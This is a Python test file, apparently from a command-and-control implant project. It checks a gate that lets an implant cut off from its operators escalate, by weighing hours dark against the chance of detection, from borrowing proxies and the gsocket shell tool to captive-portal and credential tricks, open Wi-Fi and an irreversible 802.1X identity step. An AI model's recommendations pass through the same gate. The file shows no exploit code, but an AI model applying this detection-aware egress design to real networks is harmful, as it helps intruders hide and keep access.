#!/usr/bin/env python3
"""The ladder is arithmetic, and both paths go through it.

The first draft of this design had `points` fixed per rung and the
probability pair doing the ordering, and that was wrong: with the priors
written into the table, `points * p_success > R * p_detect` is a *constant*
per rung, decided when the table is authored. Either it is set high enough
that the loudest rung always passes -- in which case the gate orders
nothing -- or low enough that it never fires, which contradicts the
appetite the human stated. The term that varies on a server run,
`effective_p_detect`, climbs with a campaign's detection count and has no
analogue on a dark implant.

So two terms move, and both are honest:

  * **`points` grows with time dark.** `points` is the value of what the
    action unlocks, and the value of a restored channel is not constant: a
    channel back in the first hour is worth a check-in, and one back after
    a week is the difference between an operation and a dead device in a
    rack.
  * **`p_detect` moves with the evidence.** `dot1x_seen` raises the
    identity rung's, because a port that authenticates is a port somebody
    configured and therefore watches. `portal_answered` lowers the borrow
    rung's, because a network that redirects every browser sees credential
    prompts answered all day.

Together: the quiet rungs are allowed almost immediately, the loud ones
cross later, and the evidence moves the crossing. **Both paths go through
it** -- the policy evaluator and the model's recommendation alike -- which
is what stops the no-model fallback reaching the loud rungs ungated.

**Where the arithmetic runs, and why it is a copy.** Not in `gate.Gate`:
that needs a SQLite connection, a `run_id`, an approvals table and an
event loop, none of which exists on an implant with no channel. The rows
and the inequality are a stdlib copy inside `beacon.py`, following the
pattern that file already uses for the rescue record, and the first class
below holds the copy against `safety.py`'s own table.

**Nothing changes on a build with no scout.** With `c2.way_out` off the
three verbs the decider has always had behave exactly as they do today --
no arithmetic, no new refusal -- and the two loud rungs are refused with
a reason. That is the distribution rule: the ladder arrives with the
scout.
"""

import base64
import os
import sys
import time
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(REPO_ROOT))

from software.agent import safety
from software.c2 import beacon as beacon_mod
from software.c2.beacon import read_egress_policy, read_way_out_policy
from software.tests import test_egress_decider as _decider
from software.tests import way_out_scratch as _scratch

_KEY = b"\x24" * 32
# The shipped beacon interval, which is how a cycle count becomes an hour.
_INTERVAL = 300
_CYCLES_PER_HOUR = 3600 // _INTERVAL


class TestTheCopyIsHeldAgainstSafetysTable(unittest.TestCase):
    """One authority for the numbers, and a copy that cannot drift."""

    def test_every_row_matches_safetys(self):
        self.assertTrue(beacon_mod._WAY_OUT_ROWS)
        for key, (points, p_success, p_detect) in \
                beacon_mod._WAY_OUT_ROWS.items():
            row = safety.WAY_OUT_TABLE[key]
            self.assertEqual((row.points, row.p_success, row.p_detect),
                             (points, p_success, p_detect), key)
            self.assertEqual(row.action_key, key)
            self.assertEqual(row.tier, safety.TIER_KNOCK, key)
            self.assertTrue(row.reason.strip(), key)

    def test_the_clamp_triple_matches_safetys(self):
        # `beacon.py:_WAY_OUT_CLAMP_SPAN/_P_MIN/_P_MAX` say in their own
        # comment that they are `safety.clamp_llm_adjustment`'s span
        # "copied with the floor and ceiling that keep a clamped value a
        # probability" -- and nothing compared the two triples. The rows
        # above were held; this was a declared copy with no comparison,
        # so the two could drift apart freely as long as each module's
        # own tests moved with it.
        #
        # Not decoration: `_WAY_OUT_P_MAX` caps rung 4's `p_detect` in
        # `_way_out_detect` and is read three times by
        # `_way_out_keeps_a_ladder`, the validator that refuses a
        # configuration collapsing the ladder. Measured: at 0.99 rung 4
        # opens at hour 10 with a legal `dot1x_detect: 0.3`; at 0.95 it
        # opens at hour **9** -- the one irreversible move an hour
        # earlier than the page's table, with nothing noticing.
        #
        # The absolute values are pinned as well as the equality,
        # because an equality alone moves with both sides at once.
        # `test_scout_model`'s loopback comparison is the model: the
        # answer is pinned, not derived.
        self.assertEqual(
            (beacon_mod._WAY_OUT_CLAMP_SPAN, beacon_mod._WAY_OUT_P_MIN,
             beacon_mod._WAY_OUT_P_MAX),
            (safety._CLAMP_SPAN, safety._P_MIN, safety._P_MAX),
            "the gate's clamp triple has drifted from safety's")
        self.assertEqual(
            (beacon_mod._WAY_OUT_CLAMP_SPAN, beacon_mod._WAY_OUT_P_MIN,
             beacon_mod._WAY_OUT_P_MAX), (0.2, 0.01, 0.99),
            "the clamp triple moved on both sides at once")

    def test_the_two_tables_hold_the_same_keys(self):
        self.assertEqual(set(beacon_mod._WAY_OUT_ROWS),
                         set(safety.WAY_OUT_TABLE))

    def test_each_rung_above_the_first_has_exactly_one_row(self):
        # Rung 1 is evidence only: it has no verb and no row, which is why
        # there are three rows and four rungs.
        self.assertEqual(sorted(beacon_mod._WAY_OUT_ROW_OF), [2, 3, 4])
        self.assertEqual(sorted(beacon_mod._WAY_OUT_ROW_OF.values()),
                         sorted(beacon_mod._WAY_OUT_ROWS))

    def test_every_verb_the_policy_may_name_has_a_rung(self):
        # A verb with no rung could not be priced, so it would reach the
        # implant's own decision ungated -- the hole this whole section
        # exists to close.
        for verb in beacon_mod.EGRESS_VERBS:
            self.assertIn(verb, beacon_mod._WAY_OUT_RUNG_OF, verb)
            self.assertIn(beacon_mod._WAY_OUT_RUNG_OF[verb],
                          beacon_mod._WAY_OUT_ROW_OF, verb)
        # **And no rung priced for a verb that does not exist.** The
        # direction above was the only one held, so a `"doh": 2` added
        # here with no entry in `EGRESS_VERBS` survived every test --
        # measured. That is not harmless: it is a priced rung nothing
        # dispatches, so the next reader of this mapping sees an arm the
        # file does not have, which is exactly the confusion the two
        # unbuilt-arm declarations below exist to prevent.
        self.assertEqual(sorted(beacon_mod._WAY_OUT_RUNG_OF),
                         sorted(beacon_mod.EGRESS_VERBS),
                         "a rung is priced for a verb the policy cannot "
                         "name, or a verb has lost its price")

    def test_both_withdrawn_arms_are_declared_unbuilt_in_the_served_file(self):
        # `beacon.py` is the **only artefact a target receives**, and two
        # arms the design drafted were not built: rung 2's "DNS over
        # HTTPS through a resolver that answered", and rung 3's
        # "time-boxed association". `docs/WAY_OUT.md` withdraws both by
        # name and `test_docs.py` pins those sentences -- but a reader of
        # the served source has no page, and the time box was declared
        # there while the DNS arm was not. One arm declared and its
        # sibling silent is the species this review keeps finding, so
        # both are held here.
        #
        # Read as text rather than through `__doc__`: these are `#`
        # comments on the module's own tuples, which is where a reader
        # looking for the verb actually arrives.
        source = Path(beacon_mod.__file__).read_text()
        for arm, needles in (
                ("rung 2's DNS arm",
                 ("The DNS arm of rung 2 is not built",
                  "DNS over HTTPS", "stays baked")),
                ("rung 3's time box",
                 ("not a time box on the association",))):
            for needle in needles:
                with self.subTest(arm=arm, says=needle):
                    self.assertIn(
                        needle, source,
                        "the served file no longer declares %s unbuilt, so "
                        "whoever reads it is left believing it exists"
                        % arm)
        # And the arms really are absent, so the declaration is not
        # describing something that quietly came back.
        self.assertNotIn("doh", [verb.lower()
                                 for verb in beacon_mod.EGRESS_VERBS])
        self.assertEqual(
            [verb for verb in beacon_mod.EGRESS_VERBS
             if beacon_mod._WAY_OUT_RUNG_OF[verb] == 2],
            ["proxy", "rediscover", "gsocket", "credential", "portal"],
            "rung 2's verbs changed; the withdrawal above may be stale")

    def test_the_rows_are_not_in_the_servers_own_risk_table(self):
        # They price *the implant's* autonomous move, whose `points` grows
        # with time dark -- a term the server's gate has no way to know.
        # `classify()` can never return one, and a row the server could
        # never reach would make the operator's gate lists and the
        # measured "reachable unattended" counts in docs/AGENT.md wrong.
        for key in safety.WAY_OUT_TABLE:
            self.assertNotIn(key, safety.RISK_TABLE, key)

    def test_the_campaign_models_refusal_of_egress_has_not_changed(self):
        self.assertEqual(safety.RISK_TABLE["egress_control"].tier,
                         safety.TIER_HARD)


class _StubSession(object):
    """A session that answers a request without making one.

    The portal rung's single `post_raw` and the credential rung's two
    writes, and nothing else: the invariant sweep below needs those verbs
    to be able to *act* so that its claim about the budget is not vacuous,
    and a sweep that posted to a portal would be a sweep that needs a
    network.
    """

    def __init__(self, acted=None, fail=False):
        self.proxies = {}
        self.headers = {}
        self._acted = acted if acted is not None else []
        self._fail = fail

    def post_raw(self, _url, _body, _headers, timeout=None):
        self._acted.append("post_raw")
        if self._fail:
            # A request that was made and did not arrive, which is the
            # situation a stuck implant is in: the sweep needs the verbs
            # to *fail* after acting, or every cell answers without an
            # `[error]` and skips the assertion.
            raise OSError("the portal did not answer")

        class _Response(object):
            status_code = 200
        return _Response()


class GateCase(_decider.DeciderCase):
    """A beacon whose stuck window is as long as a test needs."""

    def beacon(self, hours_dark=0.0, flags=(), policy=None, way_out=True,
               document=True, **extra):
        if way_out is True:
            state = getattr(self, "_state", None)
            if state is None:
                state = self._state = _scratch.scratch(self, "raccoon-gate-")
            block = {"enabled": True, "state_dir": state}
        else:
            block = way_out
        beacon = self.a_beacon(
            policy=policy,
            way_out=read_way_out_policy(block) if block else
            read_way_out_policy(None),
            **extra)
        if way_out is True:
            _scratch.assert_live(self, beacon)
        beacon._stuck_cycles = int(round(hours_dark * _CYCLES_PER_HOUR))
        for name in flags:
            beacon._rescue_flags |= beacon_mod._EGRESS_FLAG_BITS[name]
        if way_out is True and document:
            # A fresh document with an open SSID, because `radio` is this
            # class's stand-in for a loud rung and `_egress_task` declines
            # it without one. A test about the *absence* of a document
            # passes `document=False`.
            self.publish(beacon, None)
        return beacon

    def allows(self, verb, **kwargs):
        allowed, _ = self.beacon(**kwargs)._way_out_allows(verb)
        return allowed

    def numbers(self, verb, p_success=None, **kwargs):
        return self.beacon(**kwargs)._way_out_allows(verb,
                                                     p_success=p_success)

    def publish(self, beacon, recommendation):
        """A fresh scout document carrying one recommendation."""
        import time

        from software.scout import handoff
        handoff.write_document(beacon._way_out_state_dir, {
            "version": handoff.DOCUMENT_VERSION, "published": time.time(),
            "evidence": beacon._egress_state(),
            # An open network in range, as a host with a radio has. See
            # `WayOutCase.publish` for why the default carries one.
            "tap": {"flags": [],
                    "ssids": [{"ssid": "GuestWifi", "open": True}]},
            "identity_pre_spent": False, "recommendation": recommendation})


class TestTheCurve(GateCase):
    """`points` grows with time dark, from the beacon's own cycle count."""

    def test_the_first_hour_is_the_tables_own_points(self):
        self.assertEqual(self.beacon(hours_dark=0)._way_out_points(), 20)

    def test_it_grows_by_the_configured_step_each_whole_hour(self):
        for hours, points in ((0, 20), (1, 25), (2, 30), (5, 45), (16, 100)):
            with self.subTest(hours=hours):
                self.assertEqual(
                    self.beacon(hours_dark=hours)._way_out_points(), points)

    def test_it_is_capped(self):
        self.assertEqual(self.beacon(hours_dark=1000)._way_out_points(), 100)

    def test_a_part_hour_does_not_count(self):
        # Floored, not rounded: the curve is a statement about how long the
        # implant has been useless, and half an hour is not an hour.
        self.assertEqual(self.beacon(hours_dark=0.9)._way_out_points(), 20)

    def test_it_is_read_from_the_cycle_count_and_not_a_clock(self):
        # A wall clock would make the curve depend on an NTP a dropped
        # implant cannot reach.
        beacon = self.beacon(hours_dark=0)
        beacon._stuck_cycles = 3 * _CYCLES_PER_HOUR
        self.assertEqual(beacon._way_out_points(), 35)


class TestTheLadderIsArithmetic(GateCase):
    """Quiet first, loud later, and the evidence moves the crossing."""

    def test_the_borrow_rung_is_allowed_in_the_first_hour_dark(self):
        self.assertFalse(self.allows("proxy", hours_dark=0))
        self.assertTrue(self.allows("proxy", hours_dark=1))

    def test_the_radio_rung_waits_for_the_curve(self):
        self.assertFalse(self.allows("radio", hours_dark=4))
        self.assertTrue(self.allows("radio", hours_dark=5))

    def test_the_identity_rung_is_last(self):
        self.assertFalse(self.allows("identity", hours_dark=6))
        self.assertTrue(self.allows("identity", hours_dark=7))

    def test_the_rungs_cross_in_cost_order(self):
        # The property, not three numbers: whatever the table says, a
        # louder rung may never become available before a quieter one.
        #
        # **Swept over the model's estimate as well**, which is how this
        # test used to pass while the property was false. With
        # `p_success=None` the table's own ordering holds trivially; a
        # model's 0.99 on `identity`, clamped to the prior + 0.2, moved
        # rung 4's crossing from hour 7 to hour **4** while rung 3 stayed
        # at hour 5 -- the irreversible move available before the implant
        # had ever been allowed to try its own radio. The clamp bounds the
        # probability and was never going to bound the ordering, because
        # it applies only to the verb that was named.
        for proposed in (None, 0.99, 0.5, 0.01):
            for flags in ((), ("dot1x_seen",), ("portal_answered",)):
                with self.subTest(p_success=proposed, flags=flags):
                    first = {}
                    for verb in ("proxy", "radio", "identity"):
                        for hours in range(0, 60):
                            if self.beacon(hours_dark=hours, flags=flags) \
                                    ._way_out_allows(verb, proposed)[0]:
                                first[verb] = hours
                                break
                    # A rung that never crosses is the rule working, not a
                    # gap: a model pessimistic about `identity` on a port
                    # that authenticates should never reach it. What may
                    # not happen is a louder rung crossing first.
                    self.assertIn("proxy", first,
                                  "the quietest rung never crossed at all")
                    ladder = ("proxy", "radio", "identity")
                    crossed = [first[verb] for verb in ladder
                               if verb in first]
                    self.assertEqual(crossed, sorted(crossed),
                                     "the rungs cross out of cost order: %r"
                                     % (first,))
                    for louder, quieter in (("radio", "proxy"),
                                            ("identity", "radio")):
                        if louder in first:
                            self.assertIn(quieter, first,
                                          "%s crossed and %s never did: %r"
                                          % (louder, quieter, first))

    def test_a_quieter_rung_that_has_not_crossed_blocks_the_louder_one(self):
        # The mechanism, named in the refusal so the trail says it: the
        # ordering is checked against each quieter rung's own prior, never
        # against a proposed estimate, because a model's opinion about one
        # verb says nothing about another.
        allowed, numbers = self.numbers("identity", hours_dark=4,
                                        p_success=0.99)
        self.assertFalse(allowed)
        self.assertEqual(numbers["blocked_by"], "way_out_radio")
        self.assertIn("quieter", numbers["why"])
        # And the price itself did pass, which is what makes this the
        # ordering rule doing the work rather than the arithmetic.
        self.assertGreater(numbers["ev"], numbers["threshold"])

    def test_the_ordering_rule_does_not_hold_back_a_rung_on_the_table(self):
        # It is a floor and not a second curve: with no estimate at all
        # the crossings are exactly the table's, which the rest of this
        # class pins number by number.
        for verb, hours in (("proxy", 1), ("radio", 5), ("identity", 7)):
            with self.subTest(verb=verb):
                allowed, numbers = self.numbers(verb, hours_dark=hours)
                self.assertTrue(allowed)
                self.assertEqual(numbers["blocked_by"], "")

    def test_a_quieter_rung_with_nothing_to_work_on_blocks_nothing(self):
        # The page says this out loud, because it is the question an
        # operator asks of an ordering rule: the rule is about the
        # **arithmetic** and not about the hardware. On a floor with no
        # open SSID the radio rung declines every cycle it is named --
        # and rung 4 still crosses at hour 7, because what the rule
        # requires of a quieter rung is that it *crossed*, which a rung
        # with nothing to work on did.
        from software.scout import handoff

        beacon = self.beacon(hours_dark=7, document=False)
        handoff.write_document(beacon._way_out_state_dir, {
            "version": handoff.DOCUMENT_VERSION, "published": time.time(),
            "evidence": beacon._egress_state(),
            "tap": {"flags": [],
                    "ssids": [{"ssid": "CorpSecure", "open": False}]},
            "identity_pre_spent": False, "recommendation": None})

        # The radio rung has crossed by the arithmetic and declines in
        # fact -- both halves, or this is not the situation the page
        # describes.
        self.assertTrue(beacon._way_out_allows("radio")[0])
        self.assertIn("open SSID",
                      beacon._egress_nothing_to_work_on("radio"))
        self.assertIsNone(beacon._egress_task("radio"))

        allowed, numbers = beacon._way_out_allows("identity")
        self.assertTrue(allowed, "rung 4 was held shut by a rung that had "
                                 "crossed and had nothing to work on")
        self.assertEqual(numbers["blocked_by"], "")

    def test_a_quieter_rung_exactly_on_the_threshold_has_not_crossed(self):
        # The ordering rule's comparison has to be strict, as the gate's
        # own is: a quieter rung sitting *exactly* on the threshold has
        # not crossed, and counting it as crossed would let the louder
        # one go first -- the one asymmetry this rule exists to exclude.
        #
        # Reachable only at the top of the curve, which is worth knowing
        # on its own: rung 3's EV grows more slowly than rung 4's
        # (`p_success` 0.4 against 0.5), so the two cross at 99 points
        # and at the cap of 100 the *irreversible* rung is worth more by
        # the arithmetic than the radio. The first-crossing order is
        # still right -- the sweep above holds that -- and this is why it
        # is the ordering rule holding it and not the numbers.
        beacon = self.beacon(hours_dark=24)
        self.assertEqual(beacon._way_out_points(), 100)
        coefficient = float(beacon._way_out["risk_coefficient"])
        _, success, detect = beacon_mod._WAY_OUT_ROWS["way_out_radio"]
        beacon._way_out["ev_threshold"] = 100 * success - coefficient * detect

        self.assertFalse(beacon._way_out_allows("radio")[0],
                         "the quieter rung is allowed at equality")
        allowed, numbers = beacon._way_out_allows("identity")
        self.assertGreater(numbers["ev"], numbers["threshold"],
                           "the louder rung's own price did not pass, so "
                           "this test is not about the ordering rule")
        self.assertFalse(allowed)
        self.assertEqual(numbers["blocked_by"], "way_out_radio")

    def test_dot1x_seen_pushes_the_identity_rung_later(self):
        self.assertFalse(self.allows("identity", hours_dark=8,
                                     flags=["dot1x_seen"]))
        self.assertTrue(self.allows("identity", hours_dark=9,
                                    flags=["dot1x_seen"]))

    def test_portal_answered_brings_the_borrow_rung_earlier(self):
        self.assertFalse(self.allows("proxy", hours_dark=0))
        self.assertTrue(self.allows("proxy", hours_dark=0,
                                    flags=["portal_answered"]))

    def test_a_modifier_only_moves_its_own_rung(self):
        self.assertFalse(self.allows("radio", hours_dark=4,
                                     flags=["portal_answered"]))
        self.assertFalse(self.allows("proxy", hours_dark=0,
                                     flags=["dot1x_seen"]))

    def test_the_probability_stays_inside_its_bounds(self):
        # 0.8 + 0.15 is fine; a table or a configuration that pushed it
        # past 1 would make the inequality meaningless rather than strict.
        _, numbers = self.numbers("identity", hours_dark=7,
                                  flags=["dot1x_seen"])
        self.assertTrue(0.0 < numbers["p_detect"] <= 0.99)

    def test_the_numbers_say_everything_a_reader_needs(self):
        _, numbers = self.numbers("identity", hours_dark=7)
        self.assertEqual(numbers["rung"], 4)
        self.assertEqual(numbers["row"], "way_out_identity")
        self.assertEqual(numbers["points"], 55)
        self.assertEqual(numbers["p_success"], 0.5)
        self.assertEqual(numbers["p_detect_prior"], 0.8)
        self.assertEqual(numbers["p_detect"], 0.8)
        self.assertEqual(numbers["risk_coefficient"], 33)
        self.assertEqual(numbers["threshold"], 0)
        self.assertAlmostEqual(numbers["ev"], 55 * 0.5 - 33 * 0.8)
        self.assertTrue(numbers["allowed"])
        self.assertFalse(numbers["override_decisive"])


class TestAModelsEstimateIsAdvisory(GateCase):
    """Clamped to the prior, and marked when it is the only reason."""

    def test_it_is_clamped_to_plus_or_minus_two_tenths(self):
        for proposed, effective in ((0.99, 0.7), (0.01, 0.3), (0.55, 0.55)):
            with self.subTest(proposed=proposed):
                _, numbers = self.numbers("identity", hours_dark=7,
                                          p_success=proposed)
                self.assertAlmostEqual(numbers["p_success"], effective)

    def test_a_proposal_that_is_not_a_number_leaves_the_prior(self):
        for proposed in ("high", None, [], float("nan")):
            with self.subTest(proposed=proposed):
                _, numbers = self.numbers("identity", hours_dark=7,
                                          p_success=proposed)
                self.assertEqual(numbers["p_success"], 0.5)

    def test_an_infinite_proposal_is_clamped_and_not_discarded(self):
        """`json.loads` accepts `Infinity`, so a model can propose it.

        The clamp's own docstring said "not a finite number is
        discarded", which `+-inf` is and is not. The behaviour matches
        the original's `test_infinite_proposals_are_clamped_not_trusted`
        -- the span's edge, exactly where 0.99 and 0.01 land -- and the
        copy had no test for it at all, in either direction.
        """
        for proposed, effective in ((float("inf"), 0.7),
                                    (float("-inf"), 0.3)):
            with self.subTest(proposed=proposed):
                _, numbers = self.numbers("identity", hours_dark=7,
                                          p_success=proposed)
                self.assertAlmostEqual(
                    numbers["p_success"], effective,
                    msg="an infinite proposal was not clamped to the "
                        "span's edge")

    def test_a_decision_that_passed_only_on_the_override_is_marked(self):
        allowed, numbers = self.numbers("identity", hours_dark=6,
                                        p_success=0.99)
        self.assertTrue(allowed)
        self.assertTrue(numbers["override_decisive"])
        self.assertLessEqual(numbers["ev_prior"], 0)

    def test_it_cannot_rescue_a_rung_the_curve_has_not_reached(self):
        # ±0.2 is the whole latitude: a model cannot talk the implant into
        # the identity rung in the first hour.
        self.assertFalse(self.allows("identity", hours_dark=0))
        allowed, _ = self.numbers("identity", hours_dark=0, p_success=0.99)
        self.assertFalse(allowed)


class TestTheOperatorDoesNotSetTheClock(GateCase):
    """A long beacon interval must not hand the loud rungs the first cycle.

    "A rescue that starts loud" is a named anti-goal, and the whole
    quiet-first argument rests on `points` growing with time dark. Time
    dark was `stuck_cycles * interval`, and `interval` has a floor but no
    ceiling and is settable from the config *and* from the `sleep` task
    verb -- so `beacon_interval_seconds: 86400` made two stuck cycles
    read as 48 hours dark and the identity rung passed on the first cycle
    the decider may act. The design's analysis of why `points` must move
    never noticed that the operator controls the clock it moves on.
    """

    def beacon_at(self, interval, cycles):
        beacon = self.beacon(hours_dark=0)
        beacon.interval = interval
        beacon._stuck_cycles = cycles
        return beacon

    def test_a_long_interval_does_not_buy_the_identity_rung(self):
        for interval in (300, 3600, 86400, 10 ** 7):
            with self.subTest(interval=interval):
                beacon = self.beacon_at(interval, 2)
                self.assertFalse(beacon._way_out_allows("identity")[0],
                                 "two stuck cycles reached the irreversible "
                                 "rung at interval %d" % interval)

    def test_the_curve_is_bounded_by_cycles_as_well_as_by_hours(self):
        # Whichever is the slower clock. An hour of wall time is an hour,
        # and a cycle is at most one step of the curve -- so the ladder
        # needs both time *and* evidence of repeated failure.
        beacon = self.beacon_at(86400, 2)
        self.assertEqual(beacon._way_out_points(), 30)
        self.assertEqual(self.beacon_at(300, 2)._way_out_points(), 20)

    def test_a_short_interval_still_reaches_the_loud_rungs(self):
        # The other direction: a 60 s interval must not make the ladder
        # unreachable. Nine hours dark is 540 cycles either way.
        beacon = self.beacon_at(60, 9 * 60)
        self.assertTrue(beacon._way_out_allows("identity")[0])

    def test_an_interval_no_number_can_multiply_does_not_kill_the_loop(self):
        # The one input to this arithmetic that is not read from a file,
        # and so the one left with a bare `int()`. `yaml`'s `.inf`, and
        # `sleep 1e400` -- which `float()` turns into `inf` and the verb
        # reports as a success -- both reach `self.interval`, and
        # `int(inf)` raises `OverflowError`: out of all four of these,
        # out of `_way_out_publish_state`, out of `_beacon_loop`, which
        # has no guard of its own and whose comment says these two
        # cannot raise. The implant then goes dark with `_running` still
        # true, which is round 13's Critical by a fifth route.
        #
        # Set on the attribute rather than through the config, because
        # `_clamp_interval` refuses these now and this is the reader that
        # must not depend on that.
        for interval in (float("inf"), float("-inf"), float("nan"),
                         1e308, 10 ** 400, "soon", None, 0):
            with self.subTest(interval=repr(interval)):
                beacon = self.beacon_at(interval, 4)
                for name, call in (
                        ("_way_out_hours_dark",
                         lambda: beacon._way_out_hours_dark()),
                        ("_way_out_points",
                         lambda: beacon._way_out_points()),
                        ("_way_out_allows",
                         lambda: beacon._way_out_allows("identity")),
                        ("_way_out_publish_state",
                         lambda: beacon._way_out_publish_state())):
                    try:
                        call()
                    except Exception as exc:
                        self.fail("%s raised %s: %s -- out of the beacon "
                                  "thread, which has no guard"
                                  % (name, type(exc).__name__, exc))
                # And the conservative direction: a number this cannot
                # use must not read as a long outage, which is what buys
                # the irreversible rung.
                self.assertFalse(
                    beacon._way_out_allows("identity")[0],
                    "an interval of %r opened the identity rung at four "
                    "cycles" % (interval,))


class TestWithNoScoutNothingChanges(GateCase):
    """Today's behaviour exactly, and the loud rungs out of reach."""

    OFF = {"enabled": False, "state_dir": "/opt/raccoon/state"}

    def test_the_three_old_verbs_are_not_gated_at_all(self):
        for verb in ("proxy", "rediscover", "gsocket"):
            with self.subTest(verb=verb):
                self.assertTrue(self.allows(verb, hours_dark=0,
                                            way_out=self.OFF))

    def test_the_loud_rungs_are_refused_with_the_reason(self):
        for verb in ("radio", "identity"):
            with self.subTest(verb=verb):
                allowed, numbers = self.numbers(verb, hours_dark=100,
                                                way_out=self.OFF)
                self.assertFalse(allowed)
                self.assertIn("c2.way_out", numbers["why"])

    def test_a_borrow_verb_that_needs_the_scout_is_dropped(self):
        # `credential` and `portal` are rung 2, so the arithmetic lets
        # them through on a build with no scout -- and then every attempt
        # is a refusal the build *guarantees*, which spends the whole
        # budget and suppresses the gsocket latch with it. Dropped when
        # the policy is read, the way a proxy verb is dropped on a build
        # whose `c2.proxy.mode` is none, and for the same reason.
        for verb in ("credential", "portal"):
            with self.subTest(verb=verb):
                beacon = self.beacon(
                    hours_dark=5, way_out=self.OFF,
                    policy=self.policy([{"when": {"https": ["not_attempted"]},
                                         "try": verb}]))
                self.assertEqual(beacon._egress_rules, [])
                self.assertTrue(
                    any(verb in message and "c2.way_out" in message
                        for message in self.logged.warnings),
                    "nothing said why rule 1 will never fire: %r"
                    % (self.logged.warnings,))

    def test_a_dropped_borrow_verb_does_not_renumber_the_rest(self):
        # The carrier on, so rule 2 is one this build can use: a
        # `gsocket` rule is dropped too when there is no carrier, and a
        # test where *both* rules are dropped would not be about
        # numbering.
        beacon = self.beacon(
            hours_dark=5, way_out=self.OFF, gsocket=True,
            policy=self.policy([
                {"when": {"https": ["not_attempted"]}, "try": "portal"},
                {"when": {"https": ["not_attempted"]}, "try": "gsocket"}]))
        self.assertEqual([number for number, _ in beacon._egress_rules], [2])

    def test_a_dropped_verb_costs_no_budget(self):
        beacon = self.beacon(
            hours_dark=5, way_out=self.OFF,
            policy=self.policy([{"when": {"https": ["not_attempted"]},
                                 "try": "credential"}]))
        asked = self.record_attempts(beacon)
        for _ in range(5):
            beacon._egress_act()
        self.assertEqual(asked, [])
        self.assertEqual(beacon._egress_spent, 0)

    def test_with_a_scout_those_verbs_are_kept(self):
        beacon = self.beacon(
            hours_dark=5,
            policy=self.policy([{"when": {"https": ["not_attempted"]},
                                 "try": "portal"}]))
        self.assertEqual([number for number, _ in beacon._egress_rules], [1])

    def test_a_policy_rule_naming_a_loud_verb_never_fires(self):
        beacon = self.beacon(
            hours_dark=5, way_out=self.OFF,
            policy=self.policy([{"when": {"https": ["not_attempted"]},
                                 "try": "radio"}]))
        asked = self.record_attempts(beacon)
        self.assertFalse(beacon._egress_act())
        self.assertEqual(asked, [])
        self.assertTrue(any("c2.way_out" in message
                            for message in self.logged.warnings),
                        "nothing said why: %r" % (self.logged.warnings,))


class TestAVerbTheBuildGuaranteesWillRefuseIsDropped(GateCase):
    """`gsocket` on a build with no carrier, which is what ships.

    A review round found this one: `configs/raccoon.yaml` carries a
    `try: gsocket` rule and ships `c2.fallback.gsocket` off, so every
    cycle of a stuck window spent an attempt of the budget on
    `_egress_gsocket`'s "this build has no gsocket leg to start" -- three
    cycles, and the window was over before rung 2 had crossed. The rule
    is dropped when the policy is read, exactly as a borrow verb is on a
    build with no scout and a proxy verb is on a build that forbids
    proxies.
    """

    def rule(self):
        return self.policy([{"when": {"https": ["not_attempted"]},
                             "try": "gsocket"}])

    def test_the_rule_is_dropped_and_the_reason_is_said_out_loud(self):
        beacon = self.beacon(hours_dark=5, policy=self.rule())
        self.assertFalse(beacon.gsocket_enabled,
                         "this case needs a build with no carrier")
        self.assertEqual(beacon._egress_rules, [])
        self.assertTrue(
            any("gsocket" in message and "c2.fallback.gsocket" in message
                for message in self.logged.warnings),
            "nothing said why rule 1 will never fire: %r"
            % (self.logged.warnings,))

    def test_the_dropped_rule_costs_no_budget(self):
        beacon = self.beacon(hours_dark=5, policy=self.rule())
        asked = self.record_attempts(beacon)
        for _ in range(5):
            beacon._egress_act()
        self.assertEqual(asked, [])
        self.assertEqual(beacon._egress_spent, 0)

    def test_a_build_with_a_carrier_keeps_it(self):
        beacon = self.beacon(hours_dark=5, gsocket=True, policy=self.rule())
        self.assertEqual([number for number, _ in beacon._egress_rules], [1])

    def test_a_model_naming_it_declines_rather_than_spending_an_attempt(self):
        # The other path to the verb, which no reader filters: the drop
        # above is about the operator's file, and a model's recommendation
        # does not come through it.
        beacon = self.beacon(hours_dark=24, policy=self.policy([
            {"when": {"https": ["not_attempted"]}, "try": "rediscover"}]))
        self.assertIn("carrier",
                      beacon._egress_nothing_to_work_on("gsocket"))
        asked = self.record_attempts(beacon)
        self.publish(beacon, {"verb": "gsocket", "chose": "model"})
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"])
        self.assertEqual(beacon._egress_spent, 1)


class TestARuleTheArithmeticCanNeverReachSaysSo(GateCase):
    """A `radio` or `identity` rule on a build with `c2.way_out` off.

    Three classes of never-firing rule each name their rule number when
    the policy is read -- a proxy verb on a build that forbids proxies,
    `gsocket` with no carrier, a borrow verb with no scout. The fourth
    said **nothing**: with `c2.way_out` off, `_way_out_allows` refuses
    anything above `_WAY_OUT_UNGATED_RUNG` permanently, so a `radio`
    rule is inert for the life of the deployment, and
    `docs/EGRESS_DECIDER.md` sends an operator to `docs/WAY_OUT.md`
    while the build itself was silent.

    It is **kept** rather than dropped, and that distinction is the
    reason it needed its own arm: the three above are dropped because an
    attempt would cost the budget, and this one costs nothing --
    measured, `_egress_spent` stays 0 while `_egress_act` walks past it
    to the rules below. So the fix is the saying, not a drop.
    """

    def rule(self, verb="radio"):
        return self.policy([{"when": {"https": ["not_attempted"]},
                             "try": verb}])

    def test_the_reason_names_the_rule_and_the_rung(self):
        for verb, rung in (("radio", 3), ("identity", 4)):
            with self.subTest(verb=verb):
                self.logged.warnings[:] = []
                beacon = self.beacon(hours_dark=5, way_out=None,
                                     policy=self.rule(verb))
                self.assertFalse(beacon._way_out_enabled,
                                 "this case needs a build with the way out "
                                 "off")
                said = [message for message in self.logged.warnings
                        if verb in message]
                self.assertTrue(
                    said,
                    "nothing said why a %s rule can never fire: %r"
                    % (verb, self.logged.warnings))
                self.assertIn("rule 1", said[0], said[0])
                self.assertIn("rung %d" % rung, said[0], said[0])
                self.assertIn("WAY_OUT.md", said[0], said[0])

    def test_the_rule_is_kept_and_costs_no_attempt(self):
        # Kept, because the arithmetic refuses it without spending --
        # and a drop would renumber nothing but would also hide a rule
        # an operator could make work by turning `c2.way_out` on.
        beacon = self.beacon(hours_dark=5, way_out=None,
                             policy=self.rule())
        self.assertEqual([number for number, _ in beacon._egress_rules], [1])
        asked = self.record_attempts(beacon)
        for _ in range(5):
            beacon._egress_act()
        self.assertEqual(asked, [])
        self.assertEqual(beacon._egress_spent, 0)

    def test_a_build_with_the_way_out_on_says_nothing(self):
        # The guard must not cry wolf on the build the rule is for.
